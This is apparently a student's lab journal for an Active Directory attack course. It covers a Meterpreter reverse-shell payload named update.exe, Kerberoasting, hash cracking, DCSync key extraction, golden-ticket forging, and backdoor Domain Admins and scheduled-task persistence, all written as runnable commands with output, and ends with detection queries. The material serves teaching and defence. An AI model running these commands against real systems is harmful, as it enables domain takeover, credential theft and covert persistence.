# WS08: Active Directory Attack & Post-Exploitation – Tech Journal

**Student:** tcarpenter  
**Lab:** ws08.local  
**Domain SID:** S-1-5-21-308431957-3598334045-657958698  

---

## Task 1: Lab Access & Tool Check (Ungraded)

### Position-check output
```bash
hostname -I
# Mesh IP: 192.168.77.50

ping -c 2 -W 2 192.168.77.53
# DC reachable

nc -z -v -w 3 192.168.77.53 88   # Kerberos – succeeded
nc -z -v -w 3 192.168.77.53 389  # LDAP – succeeded
nc -z -v -w 3 192.168.77.53 445  # SMB – succeeded
```

<img width="421" height="118" alt="Screenshot_01" src="https://github.com/user-attachments/assets/6d658e34-abcf-455a-942f-0bfd158d3d3a" />


**Screenshot 1:** Position-check terminal output showing mesh IP + all three ports reachable.

Port 88 unlocks Kerberos attacks, 389 unlocks LDAP enumeration, 445 unlocks SMB/command execution.

---

## Task 2: Kerberos in Your Own Words (Ungraded)

### AS/TGS Exchange
1. **AS-REQ / AS-REP** – Client proves its password and receives a TGT signed with the **krbtgt** key. The PAC inside claims the user’s RID and groups.
2. **TGS-REQ / TGS-REP** – Client presents the TGT and receives a service ticket encrypted with the **service account’s** key. Any authenticated user can request a ticket for any SPN.
3. **AP-REQ** – Client presents the service ticket; the service decrypts it with its own key and trusts the PAC.

**PAC:** The PAC claims the user’s RID and group memberships. It is signed by the KDC using the krbtgt key, which is why a forged ticket can claim any identity once that key is known.

---

## Task 3: Initial Access – Catch the Callback (Required)

### Payload & Listener
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.77.50 LPORT=4444 -f exe -o update.exe
```

### Session evidence
```
[*] Meterpreter session 1 opened (192.168.77.50:4444 -> 192.168.77.100:5023)
```

```
sysinfo
Computer        : WS-06-WIN11
OS              : Windows 11 24H2 (10.0 Build 26200)
Architecture    : x64
Domain          : WS08

getuid
Server username : WS-06-WIN11\Docker
```

<img width="360" height="77" alt="Screenshot 2 - Meterpreter session" src="https://github.com/user-attachments/assets/6afdcf1d-549c-475d-9312-513e4bf6b678" />

**Screenshot 2:** Meterpreter session opened line.

<img width="390" height="91" alt="Screenshot_02" src="https://github.com/user-attachments/assets/680caf33-d9a1-4414-a72b-9a6748fcbe11" />


**Screenshot 3:** sysinfo and getuid output.

<img width="379" height="157" alt="Screenshot_03" src="https://github.com/user-attachments/assets/9ecd6951-bf4d-4019-97ae-ab36e8500b15" />


Reverse callback: the Windows box initiates the outbound connection, so no inbound ports are required on the target.

---

## Task 5: Kerberoasting – Capture the Hashes (Required)

### Command
```cmd
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 /creduser:ws08.local\student01 /credpassword:ChamplainWaze! /nowrap
```

### 3 × $krb5tgs$23$ hashes with account names
- **svc_sql** → SPN `MSSQLSvc/ws08-sql.ws08.local:1433`  
  `$krb5tgs$23$*svc_sql$ws08.local$MSSQLSvc/ws08-sql.ws08.local:1433@ws08.local*$...`

- **svc_iis** → SPN `HTTP/intranet.ws08.local`  
  `$krb5tgs$23$*svc_iis$ws08.local$HTTP/intranet.ws08.local@ws08.local*$...`

- **svc_backup** → SPN `HTTP/ws08-backup.ws08.local`  
  `$krb5tgs$23$*svc_backup$ws08.local$HTTP/ws08-backup.ws08.local@ws08.local*$...`

<img width="425" height="384" alt="Screenshot_04" src="https://github.com/user-attachments/assets/156e9aec-e6f0-4fd6-9a49-6ec02c0bd0ba" />


**Screenshot 4:** Rubeus output for svc_sql.

<img width="400" height="439" alt="Screenshot_05" src="https://github.com/user-attachments/assets/8c4f209d-efab-42b5-820a-19656362ceac" />


**Screenshot 5:** Rubeus output for svc_iis.

<img width="425" height="438" alt="Screenshot_06" src="https://github.com/user-attachments/assets/78c6d68f-4c75-4dff-9a6f-07c0b7ee4007" />


**Screenshot 6:** Rubeus output for svc_backup.

The ciphertext is encrypted with the service account’s password-derived key (RC4/etype 23), so the offline crack targets the service account, not student01.

---

## Task 6: Crack the Hashes (Required)

### Command
```bash
hashcat -m 13100 -a 0 ~/tgs.txt /tmp/pass.txt --force
hashcat -m 13100 ~/tgs.txt --show
```

### Result
Recovered 2/3.  
`sunshine1!` belongs to **svc_sql**.

<img width="596" height="659" alt="Screenshot_07" src="https://github.com/user-attachments/assets/3e359532-f816-4645-8d8c-9f0c4fa88f07" />

**Screenshot 7:** hashcat output showing recovered count and which password belongs to which SPN.

Cracking is fully offline and generates no domain events.

---

## Task 7: DCSync – Extract the Domain Keys (Elective)

### Annotated lines from the dump
```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:194b9b8917e7cbf0cd8dbbaeafd99d5c:::
WS08-DC$:1001:aad3b435b51404eeaad3b435b51404ee:14a4790a090a21e905b4cd11967b84dd:::

krbtgt:aes256-cts-hmac-sha1-96:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
```

<img width="599" height="668" alt="Screenshot_08" src="https://github.com/user-attachments/assets/d94925c1-03b8-41ff-a76e-160a21e5406f" />


**Screenshot 8:** krbtgt and WS08-DC$ NTLM lines.

<img width="600" height="169" alt="Screenshot_09" src="https://github.com/user-attachments/assets/8be43447-2e41-440f-ba65-6c7ea5e90e8b" />


**Screenshot 9:** AES256 key line for krbtgt.

DCSync uses the legitimate replication protocol. The only anomaly is that the request comes from a non-DC.

---

## Task 8: Golden Ticket – Forge & Use (Required)

### Forge
```bash
faketime '2026-12-09 16:42:00' python3 /usr/share/doc/python3-impacket/examples/ticketer.py \
    -aesKey e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 \
    -domain ws08.local -user-id 500 -groups 512 Administrator
```
Ticket saved to `Administrator.ccache` (RID 500, group 512).

### Use attempt
Attempted to list the DC’s C$ with the forged ticket under `faketime`.  
Failed with `KRB_AP_ERR_SKEW` due to the lab’s documented DC clock skew (UTC+8).

<img width="588" height="421" alt="Screenshot_10" src="https://github.com/user-attachments/assets/2d51f993-62a0-48e9-8ebf-ab12cf136311" />


**Screenshot 10:** ticketer.py success output (Saving ticket in Administrator.ccache).

<img width="614" height="420" alt="Screenshot_11" src="https://github.com/user-attachments/assets/e4547d04-65bc-469b-9b73-2d4807392d04" />


**Screenshot 11:** Clock-skew error on the C$ use attempt.

The forge itself succeeded and meets the core requirement. The use step was blocked only by the known lab clock-skew limitation.

---

## Task 11: Post-Exploitation – The Checklist (Required)

### Backdoor account in Domain Admins
```cmd
net user ws08backdoor V1g!lance2026 /add /domain
net group "Domain Admins" ws08backdoor /add /domain
net group "Domain Admins" /domain
```
Output shows **ws08backdoor** as a member of Domain Admins.

### DC scheduled task
```cmd
schtasks /create /s 192.168.77.53 /tn "WindowsUpdateCheck" /tr "cmd /c echo ws08-backdoor >> C:\Windows\Temp\ws08.txt" /sc ONSTART /ru SYSTEM /f
schtasks /query /s 192.168.77.53 /tn "WindowsUpdateCheck"
```
Task created successfully; Status: Ready.

### Artifacts left
- 4720 – user created
- 4728/4732 – added to Domain Admins
- 4698 – scheduled task created on the DC

<img width="876" height="469" alt="Screenshot_12" src="https://github.com/user-attachments/assets/84745896-79c3-416e-af18-02ff26a440a9" />

**Screenshot 12:** Domain Admins listing showing ws08backdoor.

<img width="918" height="226" alt="Screenshot_13" src="https://github.com/user-attachments/assets/f43d9c95-b5e6-4b97-bd87-29943e178770" />


**Screenshot 13:** schtasks create success.

<img width="599" height="550" alt="Screenshot_14" src="https://github.com/user-attachments/assets/a1903993-b99e-4e2f-acc8-a8e8f805a86e" />


**Screenshot 14:** schtasks query output and net view / dir of C$\Users.

---

## Task 13: Detection Write-Up (Required)

### 1. Kerberoasting
**Event ID to hunt:** 4769  
**Query:**
```
EventCode=4769 AND TicketEncryptionType=0x17
| stats count by AccountName, ServiceName
| where count > 2
```

### 2. Account creation + privileged group addition
**Event IDs to hunt:** 4720 + 4728/4732  
**Query:**
```
(EventCode=4720 OR EventCode=4728 OR EventCode=4732)
| transaction AccountName maxspan=5m
| search "Domain Admins"
```

### 3. Scheduled task persistence on DC
**Event ID to hunt:** 4698  
**Query:**
```
EventCode=4698 AND ComputerName="*DC*"
| table _time, AccountName, TaskName
```

---


